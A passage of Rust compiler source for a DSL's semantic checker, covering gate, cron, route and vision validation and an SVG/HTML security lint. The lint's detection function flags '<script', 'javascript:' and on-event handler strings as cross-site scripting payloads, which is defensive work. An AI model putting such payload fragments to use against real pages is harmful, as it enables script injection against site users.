                                "[GATE_SECURITY] gate '{}': the security field is REQUIRED — 'audit_pass' cannot be removed or disabled (the №1126 pin; the implicit mandatory audit gate rides the full check + the №1123/№1124 ratchet)",
                                g.name
                            ),
                        ));
                    }
                    Some(word) if word != "audit_pass" => {
                        result.errors.push(with_line_prefix(
                            decl,
                            format!(
                                "[GATE_SECURITY] gate '{}': security must be the literal 'audit_pass' — got '{}' (the audit-pass dictionary has ONE word, №1126; the verdict rides the full check + the №1123/№1124 ratchet)",
                                g.name, word
                            ),
                        ));
                    }
                    _ => {}
                }
                // №826 (ADR-0216): the quality metric name is ONLY a
                // METRIC_REGISTRY name — an unregistered name refuses
                // loudly (the reflex_train convention).
                if let Some(q) = &g.quality {
                    if crate::nn::metric::find_metric(&q.metric).is_none() {
                        result.errors.push(with_line_prefix(
                            decl,
                            format!(
                                "[GATE_METRIC_UNREGISTERED] gate '{}': quality metric '{}' is not registered — the METRIC_REGISTRY names: {} (№826, ADR-0216)",
                                g.name,
                                q.metric,
                                crate::nn::metric::metric_names().join(", ")
                            ),
                        ));
                    }
                }
                // The №1071 contract shape: the cost expression is the
                // dt_cost_total aggregate's .total field — nothing else.
                if let Some(c) = &g.cost {
                    if c.fn_name != "dt_cost_total" || c.field != "total" {
                        result.errors.push(with_line_prefix(
                            decl,
                            format!(
                                "[GATE_COST_SHAPE] gate '{}': cost must be dt_cost_total(\"<label>\").total <op> <bound> — got '{}.{}' (the №1071 aggregate shape, fail-closed)",
                                g.name, c.fn_name, c.field
                            ),
                        ));
                    }
                }
                // The promote block pins: the approve dictionary has ONE
                // word in №1126 (the I6 unlock vocabulary, №1125), and
                // the typed source rides the №1120 LIM-RSI-6 pin.
                if let Some(p) = &g.promote {
                    if let Some(approve) = &p.approve {
                        if approve != "operator" {
                            result.errors.push(with_line_prefix(
                                decl,
                                format!(
                                    "[GATE_APPROVE_DICT] gate '{}': promote approve must be the operator dictionary word — got '{}' (№1126; the code layer accepts ONLY the operator approve, №1125 I6)",
                                    g.name, approve
                                ),
                            ));
                        }
                    }
                    if p.source == Some(crate::ast::ShadowSource::Production) {
                        result.errors.push(with_line_prefix(
                            decl,
                            "[LIM-RSI-6] gate promote shadow source 'production' refuses loudly until RSI-3 — the typed shadow of RSI-1 measures sim_env | battery only (№1126, the №1120 pin)".to_string(),
                        ));
                    }
                }
            }
            Declaration::Flow(f) => {
                for step in &f.pipeline {
                    let known = pattern_names.contains(step)
                        || learnable_names.contains(step)
                        || builtin_names.contains(step)
                        || step == "recall";
                    if !known {
                        let has_branch_def = f.branch_defs.iter().any(|(name, _)| name == step);
                        if !has_branch_def {
                            result.errors.push(with_line_prefix(decl, format!(
                                "flow '{}': pipeline step '{}' is not a known pattern, builtin, or branch definition",
                                f.name, step
                            )));
                        }
                    }
                }
                for (_, branches) in &f.branch_defs {
                    for branch in branches {
                        if !pattern_names.contains(&branch.target)
                            && !learnable_names.contains(&branch.target)
                            && !builtin_names.contains(&branch.target)
                        {
                            result.errors.push(with_line_prefix(
                                decl,
                                format!(
                                    "flow '{}': branch '{}' target '{}' is not a known pattern",
                                    f.name, branch.label, branch.target
                                ),
                            ));
                        }
                    }
                }
            }
            Declaration::Pattern(p) => {
                // Walk expression tree: check arity and undefined functions
                for stmt in &p.body {
                    check_stmt_exprs(
                        stmt,
                        &builtin_names,
                        &pattern_param_counts,
                        &learnable_names,
                        &mut result.errors,
                    );
                }
                // №1108 (MX-009, issue #2312, ADR-0239): the cron_add
                // dispatch-target guard — the registered prompt IS a
                // dispatch-target name (CronJobSpec, src/builtins/cron.rs:
                // «a builtin or pattern NAME»), and a registration whose
                // prompt is an identifier-form literal resolving to NOTHING
                // whose cron expression would let the registration SUCCEED
                // is the Kamerton defect class: the job fails
                // [CRON_JOB_FAILED] on every tick. The ADR-0009 class
                // point (the unknown-name check the flow steps carry)
                // refuses it loudly — with two declared boundaries: a
                // `try`-wrapped registration is the program's DECLARED
                // failure path (the runtime handles the refusal), and a
                // non-identifier-form literal (free text) or a
                // runtime-known name stays outside the guard — the №418
                // contract is byte-for-byte unchanged.
                let mut cron_registrations: Vec<(String, String, bool)> = Vec::new();
                for stmt in &p.body {
                    collect_cron_add_registrations_stmt(stmt, false, &mut cron_registrations);
                }
                for (cron_expr, prompt, in_try) in &cron_registrations {
                    if *in_try {
                        continue; // the declared failure path — the runtime owns it
                    }
                    if !crate::builtins::cron::is_valid_cron_expr(cron_expr) {
                        continue; // the registration fails on the expression anyway
                    }
                    if !cron_prompt_is_identifier_form(prompt) {
                        continue; // free text or the runtime-known name — not the guard's class
                    }
                    if pattern_names.contains(prompt)
                        || learnable_names.contains(prompt)
                        || builtin_names.contains(prompt)
                    {
                        continue; // the dispatch target resolves
                    }
                    result.errors.push(with_line_prefix(
                        decl,
                        format!(
                            "cron_add: the prompt '{}' is not a known pattern, builtin, or learnable — the job would fail [CRON_JOB_FAILED] on every fire (ADR-0239); declare the pattern, resolve the name, or wrap the registration in try",
                            prompt
                        ),
                    ));
                }
                // Наряд №264: static immutability enforcement — assignment to
                // a variable not bound with `let mut` is an error here, so
                // `mlog check` catches before any backend runs it. Previously
                // the tree-walking interpreter rejected such assignments at
                // RUNTIME (contract since №14, examples/p30_assign_immutable)
                // while `mlog check` passed and the VM compiled the
                // assignment silently — three backends, three answers.
                check_pattern_mutability(&p.body, &mut result.errors);
                // №617 (ledger gh#967 §3): the variable-scope walk — an
                // undefined variable read/assignment and an opaque-concat
                // refuse at check time on BOTH backends (the runtime stays
                // the backstop; the messages are the TW лекала verbatim).
                check_pattern_variables(
                    &p.body,
                    &p.params,
                    &type_alias_map,
                    &entity_opaque,
                    &entity_names,
                    &template_names,
                    &template_param_types_resolved,
                    &pattern_param_types_resolved,
                    &mut result.errors,
                );
            }
            // Phase 6.1: Validate mlogserver block
            Declaration::MlogServer(srv) => {
                // Validate middleware names
                for mw in &srv.middleware {
                    if !VALID_MIDDLEWARE.contains(&mw.as_str()) {
                        result.errors.push(with_line_prefix(
                            decl,
                            format!(
                                "mlogserver: unknown middleware '{}'. Valid: {:?}",
                                mw, VALID_MIDDLEWARE
                            ),
                        ));
                    }
                }
                // Validate route methods and role references
                for route in &srv.routes {
                    if !VALID_METHODS.contains(&route.method.as_str()) {
                        result.errors.push(with_line_prefix(
                            decl,
                            format!(
                                "route '{}': unknown HTTP method '{}'. Valid: {:?}",
                                route.path, route.method, VALID_METHODS
                            ),
                        ));
                    }
                    for role in &route.requires {
                        // Collect role names for cross-reference
                        role_names.insert(role.clone());
                    }
                }
                // Warn if no security_headers middleware
                if !srv.middleware.contains(&"security_headers".to_string()) {
                    result.warnings.push(
                        with_line_prefix(decl, "mlogserver: no 'security_headers' middleware — recommend adding it for OWASP compliance".to_string())
                    );
                }
                // Warn if POST routes but no csrf middleware
                let has_post = srv
                    .routes
                    .iter()
                    .any(|r| r.method == "POST" || r.method == "PUT" || r.method == "DELETE");
                if has_post && !srv.middleware.contains(&"csrf".to_string()) {
                    result.warnings.push(
                        with_line_prefix(decl, "mlogserver: has mutating routes but no 'csrf' middleware — recommend adding it".to_string())
                    );
                }
                // Наряд №264: route bodies get the same immutability walk as
                // pattern bodies — TW executes route bodies through
                // eval_statements (server.rs), so the `let mut` contract
                // applies there identically; the static pass now catches the
                // violation at `mlog check` time for both serve backends.
                // Наряд №523: route bodies get the same CALL walk as pattern
                // bodies too — an undefined function inside a route body was
                // invisible to the semantic pass (the serve startup gate
                // could not see it; only the VM route compiler refused, and
                // only on the VM backend). With the walk in place the serve
                // startup gate refuses on both backends; the same-import
                // caveat as pattern bodies applies (mlog check without
                // --root has never seen imported symbols on either).
                for route in &srv.routes {
                    for stmt in &route.body {
                        check_stmt_exprs(
                            stmt,
                            &builtin_names,
                            &pattern_param_counts,
                            &learnable_names,
                            &mut result.errors,
                        );
                    }
                    check_pattern_mutability(&route.body, &mut result.errors);
                    // №617: the same variable-scope walk for route bodies —
                    // no params (the TW route env starts empty, the entities
                    // resolve as globals, server.rs:2587), the flat let/each
                    // model identical to pattern bodies.
                    check_body_variables(
                        &route.body,
                        &entity_opaque,
                        &entity_names,
                        &template_names,
                        &template_param_types_resolved,
                        &pattern_param_types_resolved,
                        &mut result.errors,
                    );
                }
            }
            // Test declarations: no semantic checks needed (statements inside are checked by patterns)
            Declaration::Test(_) => {}
            // Наряд №238 (Vision R4.1): vision declaration validation
            // (Block 2). Parser already validated the field set and the
            // policy/profile enums — semantic does NOT re-validate enums
            // (наряд Block 1.3), it checks the model SSOT list and the
            // numeric contracts. All errors carry the declaration span and
            // name the field (Block 2.4 — no silent corrections).
            Declaration::Vision(v) => {
                // Block 2.1: model must be in the SSOT list
                // (`crate::vision::KNOWN_VISION_MODELS`, R4.1 = exactly
                // ["z-image-turbo"]).
                if !crate::vision::KNOWN_VISION_MODELS.contains(&v.model.as_str()) {
                    result.errors.push(with_line_prefix(
                        decl,
                        format!(
                            "vision '{}': unknown model '{}' (known models: {})",
                            v.name,
                            v.model,
                            crate::vision::KNOWN_VISION_MODELS.join(", ")
                        ),
                    ));
                }
                // Block 2.2: steps >= 1. The value 8 is the recommended
                // distilled-NFE count for the z-image-turbo wedge (ADR-0122);
                // steps != 8 is an audit-warning, NOT an error.
                if v.steps < 1 {
                    result.errors.push(with_line_prefix(
                        decl,
                        format!("vision '{}': steps must be >= 1, got {}", v.name, v.steps),
                    ));
                } else if v.steps != 8 {
                    result.warnings.push(with_line_prefix(
                        decl,
                        format!(
                            "vision '{}': steps = {} != 8 (recommended distilled-NFE for z-image-turbo)",
                            v.name, v.steps
                        ),
                    ));
                }
                // Block 2.2: width/height — multiples of 16, range
                // 256..=4096 (VAE latent constraint).
                for (field, value) in [("width", v.width), ("height", v.height)] {
                    if value % 16 != 0 || !(256..=4096).contains(&value) {
                        result.errors.push(with_line_prefix(
                            decl,
                            format!(
                                "vision '{}': {} = {} must be a multiple of 16 in range 256..=4096 (VAE latent constraint)",
                                v.name, field, value
                            ),
                        ));
                    }
                }
                // Block 2.2: seed — any u64 is valid (parser guarantees the
                // range); no further check.
            }
            _ => {}
        }
    }

    // ── Наряд №98: Category A audit → compiler errors ──
    // SQL_DYNAMIC, SECRET_LEAK, HTML_INJECTION are structural security
    // invariants — a finding is never a legitimate false positive.
    // These run in `mlog check`/`run`/`serve`/`compile`, not just `mlog audit`.
    // Source text is not available here (we only have AST), so we pass ""
    // for line-number resolution; the check_id and message are sufficient.
    let cat_a_findings = audit_category_a(declarations, "");
    for finding in &cat_a_findings {
        match finding.severity {
            Severity::Error => {
                result.errors.push(SpannedError::at_line(
                    format!("[{}] {}", finding.check_id, finding.message),
                    finding.line,
                ));
            }
            Severity::Warning => {
                // check_html_injection currently emits Warning;
                // promote to Error per Наряд №98 Block 1 classification.
                result.errors.push(SpannedError::at_line(
                    format!("[{}] {}", finding.check_id, finding.message),
                    finding.line,
                ));
            }
            Severity::Info => {}
        }
    }

    // ── Нарjad №74: SVG/HTML security lint (ADR-0102) ──
    // AST-level analysis: detect potential injection vectors that could
    // bypass runtime escaping. See `svg_security_lint` docstring below.
    svg_security_lint(declarations, &mut result);

    // №474 (gh#742): stage 1 of the type system — the let-type inference,
    // WARN-ONLY (the №467 canon: "этап 1 (вывод let, warn-only)"). The
    // pass appends to `warnings` only — `errors` are structurally
    // untouched, no program is rejected, the runtime paths are unchanged.
    result
        .warnings
        .extend(crate::semantic_types::stage1_warnings(declarations));
    // №565 (gh#927; the audit 02.10 §7.2 W-3): the respond_html
    // TWO-ARGUMENT form is deprecated — the WARN-ONLY deprecation pass
    // (the №474 posture: warnings only, errors and both runtimes
    // untouched). See the pass docstring below.
    result
        .warnings
        .extend(respond_html_two_arg_warnings(declarations));

    // №799 (T2, gh#1488): the experimental-tier partition — the ONE
    // place. The check walk pushed [BUILTIN_EXPERIMENTAL] findings into
    // `errors` with the BuiltinExperimental kind (the walker threads
    // one vec); here they move to `warnings`: the blocking gates (№523)
    // never see them, `mlog check` stays exit-0, the human output
    // carries the class prefix. The parked kind NEVER partitions — it
    // blocks by construction (the C3 (a) tiers: parked = not callable
    // in this build, experimental = callable with a notice).
    let (experimental, rest): (Vec<_>, Vec<_>) = result
        .errors
        .into_iter()
        .partition(|e| e.kind == SemanticErrorKind::BuiltinExperimental);
    result.warnings.extend(experimental);
    result.errors = rest;

    // №1128 (issue #2340, wave RSI-1 "Substrate", plan RSI §6): the RSI
    // promote-corpus call-shape pins ride the shared semantic walk (the
    // №1121 discipline — the RSI-wave pins live on the common check,
    // byte-identical on both lanes). The refusals are built by the ONE
    // shared builders the feature-gated dispatches call, so the
    // `[RSI_*]` classes and the refusal bytes match the runtime
    // vocabulary (the mutation probe: disabling a builder goes RED on
    // its corpus slot).
    result
        .errors
        .extend(crate::rsi_corpus_pins::rsi_call_pins(declarations));

    result
}

// ── Наряд №74: SVG/HTML Security Lint ────────────────────────────────
//
// Walks the AST of every declaration and inspects all `Expr::FnCall`
// nodes. For each call to an SVG/HTML-emitting builtin (svg_text,
// svg_callout, svg_path, svg_canvas, svg_group, chart_*, diagram_*,
// html_response, escape_html), it inspects the string-literal arguments.
//
// Findings:
//
//   ERROR (potential bypass):
//     A string literal containing `<script`, `javascript:`, or `on\w+=`
//     is passed to a builtin that does NOT auto-escape that argument
//     (e.g. svg_path's `d` argument is structural and not escaped).
//     Also: a `<script` literal appearing in any string concatenation
//     that ends up in an HTML context.
//
//   WARNING (suspicious but auto-escaped):
//     A string literal containing `<script>`, `on\w+=`, etc. passed to
//     a builtin that DOES auto-escape (svg_text content, svg_callout
//     text). Runtime will escape it correctly, but the source intent
//     looks like an attempted injection — worth flagging for review.
//
// This is defense-in-depth: runtime escaping (escape_html_chars in
// svg_text, svg_callout) is the primary barrier. The lint catches the
// case where an attacker could bypass escaping by passing the payload
// to a non-escaping argument (svg_path d, svg_canvas viewbox, etc.).
//
// Whitelist: Google Fonts URLs ("https://fonts.googleapis.com/...")
// are explicitly permitted in href/src contexts — the only external
// resource allowed (matches the source repo's self_check.py rule).

/// Builtins whose string arguments are auto-escaped at runtime.
/// String literals with `<script>` here generate a WARNING (suspicious
/// but safe — runtime will escape).
///
/// chart_bar / chart_donut / chart_line / chart_area accept user labels
/// inside `data: List<Struct{label, value}>` at arg 0. Their labels are
/// escaped via escape_html_chars at runtime (defense-in-depth).
/// chart_scatter uses `List<Struct{x, y, label?}>` — same `label` key,
/// but optional and at a different struct position. The walker has a
/// special case (scan_chart_labels) that scans the list-of-structs
/// pattern by field NAME, so it works uniformly across all five shapes.
/// chart_waterfall uses `List<Struct{label, value, kind}>` — same `label`
/// key in a list-of-structs, so scan_chart_labels covers it without changes.
/// chart_boxplot uses `List<Struct{label, values}>` — same `label` key
/// in a list-of-structs, so scan_chart_labels covers it without changes.
/// chart_radar uses a DIFFERENT top-level shape (Struct{axes, series},
/// not List<Struct>), so it has its own scanner (scan_radar_labels).
/// chart_heatmap is intentionally NOT in this list — its data is purely
/// numeric (List<List<Float>>), there is no user text to scan.
const SVG_AUTO_ESCAPE_BUILTINS: &[&str] = &[
    "svg_text",
    "svg_callout",
    "chart_bar",
    "chart_donut",
    "chart_line",
    "chart_scatter",
    "chart_area",
    "chart_radar",
    "chart_waterfall",
    "chart_boxplot",
    // Наряд №81 Block 6: diagrams accept user text (label/title/description).
    //   diagram_tree / diagram_org_chart — recursive Struct{label, children}.
    //   diagram_flowchart — Struct{nodes: [{id,label}], edges: [{from,to,label?}]}.
    //   diagram_layers — List<Struct{label, description?}>.
    // All four escape text via escape_html_chars at runtime (svg.rs).
    // AST lint scans label literals as WARNINGs (defense-in-depth).
    "diagram_tree",
    "diagram_org_chart",
    "diagram_flowchart",
    "diagram_layers",
    // Наряд №82 Block 6: temporal & process diagrams.
    //   diagram_sequence  — Struct{actors: List<String>, messages: [{from,to,label?}]}.
    //     actors[] is a List<String> (NOT List<Struct>) — special scanner.
    //     messages[].label is the rendered text (from/to are idents, scanned
    //     defensively).
    //   diagram_timeline  — List<Struct{date, label, description?}> — flat
    //     list pattern, same shape as diagram_layers (3 string fields, not 2).
    //   diagram_gantt     — List<Struct{task, start, duration}> — task is
    //     the only string field; start/duration are floats, never rendered.
    //   diagram_process   — List<Struct{label, description?}> — identical
    //     shape to diagram_layers (reuses scan_layers_labels logic by name).
    //   diagram_loop      — List<Struct{label, description?}> — same shape
    //     as diagram_layers/diagram_process.
    // All five escape text via escape_html_chars at runtime (svg.rs).
    "diagram_sequence",
    "diagram_timeline",
    "diagram_gantt",
    "diagram_process",
    "diagram_loop",
    // Наряд №83 Block 6: sets & comparison diagrams.
    //   diagram_venn     — Struct{circles: [{label, value?}], overlap_label?}.
    //     circles[].label is rendered; overlap_label is a TOP-LEVEL field
    //     (NOT inside the list) — easy to forget, called out explicitly in
    //     the spec. Special scanner scan_venn_labels covers both.
    //   diagram_quadrant — Struct{x_axis_label, y_axis_label, items: [{label, x, y}]}.
    //     BOTH axis labels are TOP-LEVEL fields (not in items[]) — same
    //     "easy to forget" category as overlap_label. items[].label is the
    //     only rendered text in the list (x/y are floats). Special scanner
    //     scan_quadrant_labels covers all three.
    //   diagram_pyramid  — List<Struct{label, value?}> — same flat shape
    //     as diagram_layers (label rendered, value is float). REUSES
    //     scan_layers_labels (no new scanner for an identical shape).
    //   diagram_nested   — List<Struct{label, value?}> — identical shape
    //     to diagram_pyramid. REUSES scan_layers_labels.
    //   diagram_medallion — List<Struct{icon?, label, value?}>. label is
    //     rendered; icon is a controlled enum (validated against the 10
    //     svg_icon names at runtime), NOT user free-form text — explicitly
    //     NOT scanned per the spec. value is float. New scanner
    //     scan_medallion_labels checks only `label`.
    "diagram_venn",
    "diagram_quadrant",
    "diagram_pyramid",
    "diagram_nested",
    "diagram_medallion",
    // Наряд №84 Block 7: data & state diagrams.
    //   diagram_er — Struct{entities: [{name, fields: List<String>}], relations: [{from,to,label?}]}.
    //     entities[].name and relations[].label are rendered as text.
    //     entities[].fields is a List<String> NESTED INSIDE a struct field —
    //     this is the THIRD nesting form encountered in the SVG suite
    //     (1st: top-level List<String> like diagram_sequence.actors in Н82;
    //      2nd: List<Struct> like diagram_layers in Н81;
    //      3rd: List<String> inside a struct field, here). The scanner
    //     scan_er_labels walks both levels: per-entity name + per-field string.
    //   diagram_state — Struct{states: List<String>, transitions: [{from,to,label?}], initial?}.
    //     states[] is List<String> (same as diagram_sequence.actors — scan
    //     each StringLit directly). transitions[].label is rendered.
    //     `initial` is a TOP-LEVEL String? field (like diagram_venn.overlap_label).
    //   diagram_swimlane — Struct{lanes: List<String>, steps: [{lane,label,order}]}.
    //     lanes[] is List<String>. steps[].label is rendered (lane is an
    //     identifier, scanned defensively). steps[].order is Float, skipped.
    //   diagram_data_flow / diagram_high_level / diagram_architecture —
    //     Struct{nodes:[{id,label,icon?}], edges:[{from,to,label?}]}.
    //     Same shape as diagram_flowchart (Н81) — REUSES scan_flowchart_labels
    //     (no new scanner for an identical shape, per spec: "переиспользовать
    //     сканер, не писать заново для каждой из трёх").
    //     For diagram_architecture, the `icon` field is a controlled enum
    //     (validated against svg_icon's 10 names at runtime) — NOT scanned,
    //     same decision as diagram_medallion.
    "diagram_er",
    "diagram_state",
    "diagram_swimlane",
    "diagram_data_flow",
    "diagram_high_level",
    "diagram_architecture",
    // Наряд №1046 (issue #2167): diagram_treemap — List<Struct{label,
    //     value}> — the SAME flat shape as diagram_layers/diagram_pyramid
    //     (label rendered, value is a float). REUSES scan_layers_labels —
    //     no new scanner for an identical shape, per the Н83 precedent.
    "diagram_treemap",
    // Наряд №1047 (issue #2168): diagram_kanban — the FOURTH nesting
    //     form: Struct{columns: List<Struct{label, cards: List<Struct{
    //     label, meta?}}>}>. Column labels, card labels and card meta
    //     are all rendered. New scanner scan_kanban_labels walks all
    //     three string surfaces (modeled on scan_er_labels).
    "diagram_kanban",
    // Наряд №1048 (issue #2169): diagram_wardley — components[].label
    //     is the SAME flat shape as diagram_layers (checked inline);
    //     stages[] is a direct List<String> of the rendered zone
    //     captions. links[].from/to are references into the component
    //     labels, NOT rendered text — the runtime refuses unknown
    //     endpoints by name, so that surface is closed there.
    //     New scanner scan_wardley_labels covers both rendered surfaces.
    "diagram_wardley",
];

/// Builtins whose string arguments are NOT auto-escaped (structural).
/// String literals with `<script>` here generate an ERROR (injection
/// vector — runtime cannot catch it).
///
/// [Наряд №92 Category 2] These 4 builtins are covered by this separate,
/// stricter lint path (ERROR not WARNING). Each has runtime validation
/// that rejects dangerous inputs:
///   svg_path          — d argument validated: rejects < and > chars
///   svg_canvas        — viewbox validated: must be exactly 4 numbers
///   svg_group         — transform escaped via escape_attr(); children
///                        are trusted prior-builtin outputs (not user text)
///   svg_sketchy_filter — id escaped via escape_attr()
const SVG_NO_ESCAPE_BUILTINS: &[&str] = &[
    "svg_path",           // d is path-data mini-language, not escaped
    "svg_canvas",         // viewbox is structural, not escaped
    "svg_group",          // transform is structural, not escaped
    "svg_sketchy_filter", // id is structural, validated but not escaped as text
];

// [Наряд №92 Category 1] Builtins intentionally NOT in either
// SVG_AUTO_ESCAPE_BUILTINS or SVG_NO_ESCAPE_BUILTINS.
//
// None of these accept free-form user text that is inserted as-is
// into SVG markup. Each is excluded for a documented reason:
//
//   svg_rect / svg_circle / svg_line — attribute values only (fill,
//     stroke, color strings), escaped at runtime via escape_attr().
//     No text *content* inserted between XML tags.
//
//   svg_icon — name is a validated enum (10 known icon names, error
//     on unknown); color is an escaped attribute. No free-form text
//     injection surface.
//
//   diagram_style — returns a DiagramStyle Struct, NOT SVG markup.
//     Color strings are consumed and escaped by downstream builtins
//     (chart_*/diagram_*), which are in SVG_AUTO_ESCAPE_BUILTINS.
//
//   color_palette — returns a DiagramStyle Struct, NOT SVG markup.
//     intent/mode are validated enums; no SVG output at all.
//
//   svg_generate — kind/intent are validated enums. Procedural
//     background generation with no free-form text output.
//
//   svg_canvas_preset — preset_name is a validated enum; viewbox
//     validated as 4 numbers; children are trusted prior-builtin
//     outputs (same trust model as svg_group/svg_canvas children).
//
//   chart_heatmap — pure numeric grid (List<List<Float>>). No user
//     text at all. Documented exclusion per Наряд №79.
//
//   infographic_qa — read-only analysis of an SVG string, produces
//     no new markup. Documented exclusion per Наряд №89.
//
//   template_render — template is trusted code; data values escaped
//     at runtime via escape_html_chars. Documented exclusion per
//     Наряд №86.
//
//   НАРЯД №117 string builtins (trim_start, trim_end, truncate,
//     slugify, word_wrap, capitalize, title_case) — pure string
//     transformations. No SVG markup produced, no user text
//     inserted into HTML/SVG. Not applicable to SVG escape
//     classification.
//
//   НАРЯД №118 collection builtins (unique, chunk, sort) — pure
//     list transformations. No SVG/HTML markup produced.
//     Not applicable to SVG escape classification.

// Argument indices that are auto-escaped within SVG_AUTO_ESCAPE_BUILTINS.
// For svg_text: arg 2 (content). For svg_callout: arg 0 (text).
fn auto_escaped_arg_index(builtin: &str) -> Option<usize> {
    match builtin {
        "svg_text" => Some(2),
        "svg_callout" => Some(0),
        _ => None,
    }
}

/// Detect potential XSS/injection payload in a string literal.
/// Returns Some(reason) if the string looks dangerous.
fn detect_xss_payload(s: &str) -> Option<&'static str> {
    let lower = s.to_lowercase();
    if lower.contains("<script") {
        return Some("contains <script> tag");
    }
    if lower.contains("javascript:") {
        return Some("contains javascript: URL");
    }
    // on<event>= attributes: onclick=, onload=, onerror=, etc.
    // Match `on` followed by 2+ letters followed by `=`
    //
    // N0 (gh#1209, PE-1): the `on` prefix must sit at a WORD BOUNDARY —
    // the byte before it must not be [A-Za-z0-9_-]. Without the boundary
    // `content=` in `<meta content=...>` matched (the `on` inside the
    // word) — the false positive that flagged every page carrying a
    // meta/content attribute. Optional spaces/tabs are allowed between
    // the handler name and `=`: `<div onLoad = "x">` is still an event
    // handler in HTML (before the fix the `=` was required immediately
    // after the letters and this slipped through).
    let bytes = s.as_bytes();
    let is_word_byte = |b: u8| b.is_ascii_alphanumeric() || b == b'_' || b == b'-';
    let mut i = 0;
    while i + 2 < bytes.len() {
        if bytes[i] == b'o' && bytes[i + 1] == b'n' {
            let at_boundary = i == 0 || !is_word_byte(bytes[i - 1]);
            if at_boundary {
                // Check that what follows is letters then (optional
                // spaces then) '='
                let mut j = i + 2;
                let mut letter_count = 0;
                while j < bytes.len() && bytes[j].is_ascii_alphabetic() {
                    letter_count += 1;
                    j += 1;
                }
                if letter_count >= 2 {
                    while j < bytes.len() && (bytes[j] == b' ' || bytes[j] == b'\t') {
                        j += 1;
                    }
                    if j < bytes.len() && bytes[j] == b'=' {
                        return Some("contains onX event handler attribute");
                    }
                }
            }
        }
        i += 1;
    }
    None
}

/// Check if a URL is on the whitelist (Google Fonts only).
fn is_whitelisted_url(url: &str) -> bool {
    let trimmed = url.trim();
    // Allow Google Fonts CSS and font files
    if trimmed.starts_with("https://fonts.googleapis.com/") {
        return true;
    }
    if trimmed.starts_with("https://fonts.gstatic.com/") {
        return true;
    }
    // Allow data: URIs for SVG inline (common for icons)
    if trimmed.starts_with("data:image/svg+xml") {
        return true;
    }
    false
}

/// Scan chart_* `data` arg (arg 0) for XSS payloads in label string
/// literals. The data arg is a List literal of Struct literals:
///   chart_bar / chart_donut / chart_line / chart_area:
///     [{label: "...", value: 10.0}, ...]
///   chart_scatter:
///     [{x: 1.0, y: 2.0, label: "..."}, ...]   (label OPTIONAL)
///   chart_boxplot:
///     [{label: "...", values: [1.0, 2.0, ...]}, ...]
/// For each struct, we look up the `label` field BY NAME (not position).
/// This makes the scanner shape-agnostic: it catches <script> in label
/// regardless of whether label is the first, second, or third field, and
/// regardless of whether other fields (x, y, value, values) are present.
/// If the struct has no `label` field at all (legal for chart_scatter),
/// the scanner simply skips it — no label, no injection vector.
///
/// If the `label` value is a StringLit with an XSS payload, we emit a
/// WARNING (runtime escapes label text via escape_html_chars — this is
/// a defense-in-depth review hint, not a hard error).
fn scan_chart_labels(fn_name: &str, args: &[Expr], result: &mut AnalysisResult) {
    if let Some(Expr::List { items, .. }) = args.first() {
        for item in items {
            if let Expr::StructLit { fields, .. } = item {
                if let Some(label_expr) = fields.get("label") {
                    if let Expr::StringLit { value: s, .. } = label_expr {
                        if let Some(reason) = detect_xss_payload(s) {
                            result.warnings.push(SpannedError::at_expr(
                                label_expr,
                                format!(
                                    "security: {} data[].label string literal {} — runtime will escape, but review intent",
                                    fn_name, reason
                                ),
                            ));
                        }
                    }
                }
            }
        }
    }
}

/// Scan chart_radar `data` arg (arg 0) for XSS payloads. Radar has a
/// DIFFERENT top-level shape from other chart_* builtins — it's a
/// Struct with two List fields, not a List of Structs:
///   Struct {
///     axes:  List<String>,                  // scan each StringLit
///     series: List<Struct{name, values}>,   // scan each series.name
///   }
///
/// We look up `axes` and `series` by field name on the top-level
/// StructLit. For `axes`, the elements are StringLits directly (no
/// struct wrapping) — so we scan them in place. For `series`, each
/// element is a StructLit and we look up its `name` field by key
/// (same approach as scan_chart_labels, just one struct level deeper).
///
/// If any string literal carries an XSS payload, we emit a WARNING
/// (runtime escapes via escape_html_chars — defense-in-depth, not a
/// hard error). The warning identifies WHICH field is suspicious
/// (axes vs series[].name) so the caller can locate the input.
fn scan_radar_labels(fn_name: &str, args: &[Expr], result: &mut AnalysisResult) {
    if let Some(Expr::StructLit { fields, .. }) = args.first() {
        // axes: List<String> — scan each StringLit directly
        if let Some(Expr::List {
            items: axes_items, ..
        }) = fields.get("axes")
        {
            for axis in axes_items {
                if let Expr::StringLit { value: s, .. } = axis {
                    if let Some(reason) = detect_xss_payload(s) {
                        result.warnings.push(SpannedError::at_expr(
                            axis,
                            format!(
                                "security: {} data.axes string literal {} — runtime will escape, but review intent",
                                fn_name, reason
                            ),
                        ));
                    }
                }
            }
        }
        // series: List<Struct{name, values}> — scan each series.name
        if let Some(Expr::List {
            items: series_items,
            ..
        }) = fields.get("series")
        {
            for item in series_items {
                if let Expr::StructLit {
                    fields: series_fields,
                    ..
                } = item
                {
                    if let Some(name_expr) = series_fields.get("name") {
                        if let Expr::StringLit { value: s, .. } = name_expr {
                            if let Some(reason) = detect_xss_payload(s) {
                                result.warnings.push(SpannedError::at_expr(
                                    name_expr,
                                    format!(
                                        "security: {} data.series[].name string literal {} — runtime will escape, but review intent",
                                        fn_name, reason
                                    ),
                                ));
                            }
                        }
                    }
                }
            }
        }
    }
}

/// Наряд №81 Block 6 — recursive scanner for `diagram_tree` /
/// `diagram_org_chart` data shapes.
///
/// Both functions accept `Struct { label, title?, children }` where
/// `children` is `List<Struct>` of the SAME shape — i.e. the nesting
/// depth is unbounded. The existing `scan_chart_labels` only scans
/// ONE level (it iterates a List<Struct> literal and looks up `label`
/// on each element). It does NOT recurse into a `children` field —
/// which means an injection at depth ≥ 2 would slip past it.
///
/// This function walks the recursive struct: at each level we look up
/// `label` (and `title` if present) as StringLit fields and check for
/// XSS payloads. We then descend into the `children` List and recurse
/// on each child Struct.
///
/// `path` is used in the warning message so the caller can locate the
/// offending node (e.g. "root.children[1].children[2].label") — this
/// is essential because the recursive structure can be deeply nested
/// and a generic "label contains <script>" warning would be useless.
///
/// `allow_title` controls whether `title` is scanned (diagram_org_chart
/// allows it; diagram_tree ignores the field even if present, but we
/// still scan it defensively — better to over-warn than miss a payload
/// at the call site that uses diagram_tree but actually provides title).
fn scan_tree_labels_recursive(
    fn_name: &str,
    arg: &Expr,
    path: &str,
    allow_title: bool,
    result: &mut AnalysisResult,
) {
    if let Expr::StructLit { fields, .. } = arg {
        // Scan `label` (always present per spec — required field)
        if let Some(label_expr) = fields.get("label") {
            if let Expr::StringLit { value: s, .. } = label_expr {
                if let Some(reason) = detect_xss_payload(s) {
                    result.warnings.push(SpannedError::at_expr(
                        label_expr,
                        format!(
                            "security: {} data.{}.label string literal {} — runtime will escape, but review intent",
                            fn_name, path, reason
                        ),
